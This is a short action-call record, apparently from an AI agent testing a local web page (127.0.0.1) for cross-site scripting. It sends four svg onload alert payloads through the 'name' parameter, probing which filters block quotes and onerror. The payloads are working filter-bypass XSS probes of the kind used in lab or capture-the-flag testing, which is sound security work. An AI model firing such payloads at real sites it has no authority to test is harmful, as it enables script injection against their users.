# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试不含单引号与 onerror 的 svg onload payload，确认反射与剩余过滤","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-body-size":4096,"max-requests":4,"method":"GET","query":{"name":"{{params(payload)}}"},"url":"http://127.0.0.1:32923/page","variables":{"payload":["\u003csvg onload=alert(1)\u003e","\u003csvg onload=alert(`XSS`)\u003e","\u003csvg/onload=alert(1)\u003e","\u003csvg onload=alert(document.domain)\u003e"]}},"identifier":"svg_onload_quote_free_test"}
```

